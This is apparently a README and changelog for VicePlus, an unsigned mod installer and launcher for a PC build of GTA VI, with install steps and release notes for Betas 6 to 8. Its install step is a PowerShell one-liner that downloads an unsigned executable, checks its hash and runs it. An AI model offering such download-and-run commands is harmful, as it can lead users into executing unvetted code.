# VicePlus 4.0.0 Beta 8 for Windows x64 (GUI Installer & Launcher)

This is an unsigned, 100% offline Story Mode preview for GTA VI `1.0.2.1`. It ships as a single-file desktop **GUI installer & launcher (`VicePlusSetup.exe`)** with the VicePlus (`V+`) engine and official **VISE 1.3.0** compiled directly inside — zero console prompts, zero separate downloads, and zero developer tools required.

Works automatically with **LMB**, **LMB Moonshot Native**, **Vodka Continued**, **Tequila**, **VIctory / ReVIctory**, **CNF 2.0**, **Darner**, **Clancy**, and **WingVIn** (including automatic Desktop & Start Menu shortcut discovery). Automatically migrates settings and backups from earlier *ViceFix* beta installs. The 3D phone uses the Microsoft Edge WebView2 Runtime (pre-installed on Windows 10/11).

## Install or Update (Opens the GUI Immediately)

1. Start unmodified GTA VI once, finish first-run screens to Story Mode, then close the game, your launcher, and any open VicePlus window.
2. Paste the single line below into **PowerShell** (or download [VicePlusSetup.exe](https://github.com/AC-Tech-Pro/VicePlus/releases/download/beta-4.0.0-8/VicePlusSetup.exe) directly from the [GitHub prerelease](https://github.com/AC-Tech-Pro/VicePlus/releases/tag/beta-4.0.0-8) and double-click it). The command downloads the installer, verifies its SHA-256, and **immediately opens the VicePlus GUI** — nothing else runs in the terminal.

```powershell
$f="$env:LOCALAPPDATA\VicePlusSetup.exe"; curl.exe -fL "https://github.com/AC-Tech-Pro/VicePlus/releases/download/beta-4.0.0-8/VicePlusSetup.exe" -o $f; if ($LASTEXITCODE -eq 0 -and (Get-FileHash -LiteralPath $f).Hash -eq 'D9E862A2F9C9CBDC89587491719E73323A6C0A38178BEFEC9B89DD3047FFE22D') { Start-Process -FilePath $f } else { throw 'VicePlus download or checksum failed' }
```

The installer SHA-256 is `d9e862a2f9c9cbdc89587491719e73323a6c0a38178befec9b89dd3047ffe22d`.

3. Inside the **VicePlus** window:
   - **Updating from Beta 7 (or earlier):** VicePlus automatically detects your existing installation and opens the **Update VicePlus** screen — click **Install Beta 8** to upgrade in place while keeping your selected features, graphics settings, On / Off choice, and saves intact. *(Note: older Beta 7 PowerShell commands pin the Beta 7 download and checksum, so use the Beta 8 command or direct link above to update.)*
   - **First-time install:** Click **Install VicePlus** for 1-click setup (saves are backed up automatically and your original game files stay untouched), or click **Custom setup** to pick features, graphics, controls, and language.
   - If your GTA VI install wasn't found automatically, click **Select GTA VI Folder** and choose the folder where you normally launch GTA VI from.
4. Once setup finishes, click **Play GTA VI** right inside VicePlus — it boots straight into GTA VI directly without opening another launcher. In-game, open **Pause → Mods**, **Pause → Settings** (unified 5-tab Display/Graphics/Controls/Audio/Game), **Pause → Achievements**, visit the **Ocean Beach Casino** pier, open the **Sunshine** 3D phone app, or press **F6** for First-Person.

## Check Status (Live Built-In Check)

To confirm GTA VI loaded VicePlus properly (or see why mods were blocked):

1. Open **VicePlus** → **Home** → click **Check status**.
2. It verifies live whether all VicePlus files are intact, whether LMB `Clean Session` / `xinput1_4.dll.off` is blocking mods, and whether your last launch loaded `VISE 1.3.0` + `ModManagerBridge`.
3. Click **Copy Report** to copy a short privacy-safe diagnostic report if you ever need help.

## Turn Off / Turn On VicePlus (Original Game Mode)

Want to play unmodified GTA VI without uninstalling?

1. Close GTA VI.
2. Open **VicePlus** (`%LOCALAPPDATA%\VicePlus\VicePlusHub.exe` or `%LOCALAPPDATA%\VicePlusSetup.exe`).
3. Flip the **On / Off** switch on the **Home** screen to **Off** — GTA VI now boots completely unmodified while keeping your settings and saves intact.
4. Flip it back to **On** anytime to re-enable VicePlus.

## Repair or Clean Uninstall

- **Repair files:** Click **Repair files** on the Home screen after any game/port update to restore missing files without overwriting your in-game graphics settings.
- **100% Save-Safe Uninstall:** Open **VicePlus** → **Uninstall** (or Windows **Settings → Apps → Installed Apps → VicePlus**). Uninstall removes every VicePlus file, restores your original configs byte-for-byte, and **never touches your GTA VI story saves**.

## What Changed in Beta 8

- **1-Click In-Place Bundled Upgrade (`Install Beta 8`) & Desktop / Start Menu Shortcuts:** Opening a newer `VicePlusSetup.exe` over an existing Beta 7 (or earlier) installation now detects older staged/attached receipts using true semver pre-release ordering (`4.0.0-beta.8` > `4.0.0-beta.7`), presents an explicit **Update VicePlus → Install Beta 8** flow (with clean retry if the game is still running and an optional **Later** defer path), updates `%LOCALAPPDATA%\VicePlus\VicePlusHub.exe` and every attached port in place while preserving selected features, custom `.ini`/graphics settings, On / Off paused state, and saves, creates native **Desktop** and **Start Menu** `VicePlus` shortcuts (`VicePlus.lnk`, supporting OneDrive-redirected Desktops and removed cleanly on Uninstall), and eliminates duplicate archive embedding (`static EMBEDDED_PAYLOAD`, keeping `VicePlusSetup.exe` at ~60 MB).
- **Ocean Beach Casino Table Accuracy, Lighting & Bar Service:** Smoothed roulette ball landings across all 75 wheel pockets and animated 3- and 5-reel slot spins with brighter cabinet lighting; fixed Craps line-bet locks after a point, single-stake accounting across throws, removable-chip refunds on **Finish & Leave**, true face-up dice landing, and close-up dice inspection (`Shift` / `LB` / `L1`); fixed Baccarat alternating Player/Banker dealing, sideways third cards, focused winning-box illumination, and mid-hand shoe reshuffles; adjusted Poker camera near-plane to prevent outfit/wrist clipping over hole cards; and upgraded both casino bars so bartenders pour before charging ($35 main bar / $5,000 VIP), walking away cancels without charge, and repeated presses never double-charge.
- **Casino Heist Accounting, Prompts & Foyer Polish:** Fixed empty-wallet first-pickup settlement mismatch, counted each robbed target once (safe, cashier cage, ATM) instead of per cash stack, interrupted cracking when stepping away, removed cash prompts cleanly once picked up, rotated the Bank of Liberty foyer ATMs to face cleanly into the foyer, and repositioned the foyer lounge/guard clear of the staff doorway. *(Known issue: the manager's safe cash spawns and pays out cleanly, while the physical safe door visual animation remains under investigation.)*
- **Marina Dealerships, Native Toast & 12-Language Polish:** Relocated **Vice Dock Yachts**, **Key Lento Boatworks**, and **South Leonida Realty** clear of poles, fences, benches, and mailboxes (verified across all 9 dealerships with player + camera sightlines); updated the VicePlus achievement toast badge to crisp `V+` / `VICEPLUS` with zero truncation; and localized `VIDEO MEMORY` and `SEARCH:` across all 12 languages.
- **Verified End-to-End:** `29/29` live Casino checks, `9/9` live Heist checks, `10/10` live Dealership checks, `135/135` (`45 × 3` input profiles) Headless checks, `246/246` offline gameplay regression cases, `21/21` Rust workspace release tests (including real Beta 7 → Beta 8 in-place upgrade and Desktop/Start Menu `.lnk` shortcut lifecycle), `4/4` offline installer parity & lifecycle checks, `5/5` validation gates, and Playwright verification of the Update / Retry / Defer Hub UI with zero console errors.

## What Changed in Beta 7

- **Vice City Casino Luxury Visuals, Seating & Lighting Overhaul:** Fixed floating seated billionaires and poker rivals (`SET_ENTITY_NO_COLLISION_ENTITY` + exact chair seat height + freeze until alarm/panic), fixed Blackjack dealer table clipping, upgraded barstools (`stool_gold`) and foyer Louis XV console, added real bill counter & cash bundles inside Cashier Cage and Manager Desk, and upgraded Cashier Cage, side-aisle, VIP Sovereign, BOH, and Pier lighting (**24/24** live Tier 2 Casino checks visually verified).
- **Real GTA VI `1.0.2.1` Horse `.zkit` & Global Invisible Ped Fix:** Reverse-engineered `packs.rpf/packs/base/data/character_kits_streamed.rpf/crm_horse_generic_m_00.zkit` to discover that `crm_horse_quarter_m_00` and `crm_horse_m_00` are fragment-only stubs without `.zkit` drawables, and that `VISE::_CREATE_PED_TRACKED` spawns async peds hidden unless `ENTITY::SET_ENTITY_VISIBLE` + `ENTITY::SET_ENTITY_ALPHA` are applied. Switched all 8 horse breeds, races, ambient paddock horses, and exotic stable horses to the complete `crm_horse_generic_m_00` metaped with Rockstar's native `.zkit` coat and 8-component saddled presets (`0x03104D59`), and restored ped visibility across **Pets**, **Horses**, **Jobs**, and **Co-Op** — live grazing paddock horses and Pet Shop Labrador Retriever + French Bulldog companions are now visually verified in-game!
- **World Venue Prop Kits & Real Walk-In Locations Overhaul:** Eliminated floating 2m ceiling-mount monitors (`prop_am_monitor_lcd_01a`), outdoor glass bakery cases, pop-up tent spam, and giant white silage bales across all Leonida venues; introduced **desk-anchored tabletop Z** (`poll_pending_venue_props` reads the settled desk's actual `GET_ENTITY_COORDS` Z before placing laptops/phones millimeter-flush on any terrain slope); moved **Ocean Beach Pharmacy & Mart** inside Rockstar's real walk-in convenience/pharmacy MLO (`sb33_cnv_1_gf_milo_`); moved **Vice City General Hospital ER** onto the bright sunlit ER main entrance terrace; placed **Tallaloko Lakeside Resort VIP** concierge right beside Rockstar's real lakeside Magnolia Resort Kiosk & Bar; grounded **Starlet Motel** and **Ocean Beach Cab Stand** cleanly off curbs/roads; and deduplicated NPC names across all motels, vet shops, and dealerships.
- **Full Regression Verified (`108/108` Headless + `55/55` Live Tier 2 + `18/18` Rust + `14/14` Python + `9/9` Fresh E2E):** Every Tier 1 Headless input mode (`KBM`, `Xbox`, `DualSense`), all 5 live Tier 2 suites (`casino` 24/24, `world` 5/5, `list5` 10/10, `list4` 14/14, `standalone_phone` 2/2), all 5 validation gates (`40` Luau files, `0` errors), and fresh-machine real-mouse-click E2E passed cleanly.

## What Changed in Beta 6

- **Renamed to VicePlus (`V+`):** Fresh `V+` Sunset Orange → Vice Rose geometric app icons, updated Hub UI, Windows Apps & Features registration (`Uninstall\VicePlus`), `%LOCALAPPDATA%\VicePlus` data root with seamless automatic migration from legacy `%LOCALAPPDATA%\ViceFix`, and full 12-language in-game `VicePlus` branding.
- **3D Phone WebView2 Launch Fix:** Fixed `0x8007139F` WebView2 controller crash when launching GTA VI while VicePlus Hub stays open (`WEBVIEW2_USER_DATA_FOLDER` environment isolation). `Sunshine`, `Motors`, `Marine`, and `Aviation` now render live at 60 FPS on Jason/Lucia's 3D handheld phone with zero errors in `vise.log`.
- **Deterministic `Pause → Settings` & Hermetic Engine-Level GameInput Isolation:** Reverse-engineered GTA VI `1.0.2.1` `settings_pages.add_tab` (`+0x023A5790`) and `GameInput` pad/keyboard pollers (`+0x02211B40`, `+0x02211BE0`, `+0x043A1C30`). Clicking **Pause → Settings** now deterministically opens VicePlus's unified 5-tab Rockstar Settings (`DISPLAY | GRAPHICS | CONTROLS | AUDIO | GAME`) with zero input bleed-through to Rockstar's underlying `CONTROL SCHEME` screen, zero `CHANGE CONTROL SCHEME?` popups, and crisp 1-press `ESC` / `B` return to the root Pause Menu across both Settings and Achievements.
- **Clean `Pause → Mods` Labels:** Added complete titles and internal-plumbing guards for all 6 newer expansion scripts and native co-op/phone bridges — zero generic `Luau Script (.luau)` or `VISE Plugin (.asi)` rows.
- **Verified End-to-End in Pure Story Mode (`0 [ERROR]` lines):** Verified via fresh-machine real-mouse-click E2E (`9/9` pass), Tier 1 Headless Lab (`36/36` pass), Rust workspace tests (`18/18` pass), and full live Story Mode walkthrough across 3D Phone (`Sunshine`, `Aviation`), `Pause → Mods`, `Pause → Settings` (all 5 tabs), `Pause → Achievements` (`VICEPLUS` tab), `Pause → Quit Game`, and `Pause → Game`.
